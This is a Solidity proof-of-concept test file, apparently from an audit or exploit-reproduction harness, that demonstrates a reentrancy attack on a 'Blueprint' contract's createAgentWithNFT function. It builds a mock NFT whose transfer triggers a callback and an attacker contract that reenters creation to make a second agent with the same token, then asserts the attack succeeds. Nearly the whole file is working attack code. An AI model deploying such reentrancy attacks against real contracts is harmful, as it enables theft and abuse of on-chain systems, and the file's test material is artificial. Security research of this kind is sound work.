// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IERC721ReceiverMin_594_L02_r1 {
    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4);
}

interface IBlueprintAgent_594_L02_r1 {
    function createAgentWithNFT(
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        uint256 tokenId
    ) external returns (bytes32 requestID);
}

contract ReentrantNFT_594_L02_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }

    function safeTransferFrom(address from, address to, uint256 id) external {
        require(ownerOf[id] == from, "not owner");
        ownerOf[id] = to;
        if (to.code.length > 0) {
            IERC721ReceiverMin_594_L02_r1(to).onERC721Received(msg.sender, from, id, "");
        }
    }
}

contract AttackerReceiver_594_L02_r1 {
    address public blueprint;
    ReentrantNFT_594_L02_r1 public nft;
    bytes32 public projectId;
    uint256 public tokenId;
    bytes32 public lastRequestId;
    bool public called;

    constructor(address _blueprint, ReentrantNFT_594_L02_r1 _nft) {
        blueprint = _blueprint;
        nft = _nft;
    }

    function setProject(bytes32 p, uint256 t) external {
        projectId = p;
        tokenId = t;
    }

    function attack() external {
        nft.safeTransferFrom(address(this), address(this), tokenId);
    }

    function createAgain(bytes32 p) external returns (bytes32) {
        return IBlueprintAgent_594_L02_r1(blueprint).createAgentWithNFT(
            p, "proposal", address(0), "url", tokenId
        );
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (!called) {
            called = true;
            lastRequestId = IBlueprintAgent_594_L02_r1(blueprint).createAgentWithNFT(
                projectId, "proposal", address(0), "url", tokenId
            );
        }
        return IERC721ReceiverMin_594_L02_r1.onERC721Received.selector;
    }
}

contract Exploit_594_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        ReentrantNFT_594_L02_r1 nft = new ReentrantNFT_594_L02_r1();
        AttackerReceiver_594_L02_r1 attacker = new AttackerReceiver_594_L02_r1(address(blueprint), nft);
        nft.mint(address(attacker), 1);

        blueprint.setNFTContractAddress(address(nft));
        _attacker(address(attacker));

        attacker.setProject(keccak256("p1"), 1);
        attacker.attack();
        assertTrue(attacker.called(), "callback not executed");

        bool ok;
        try attacker.createAgain(keccak256("p2")) returns (bytes32) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "reentrancy did not allow second agent");
    }
}
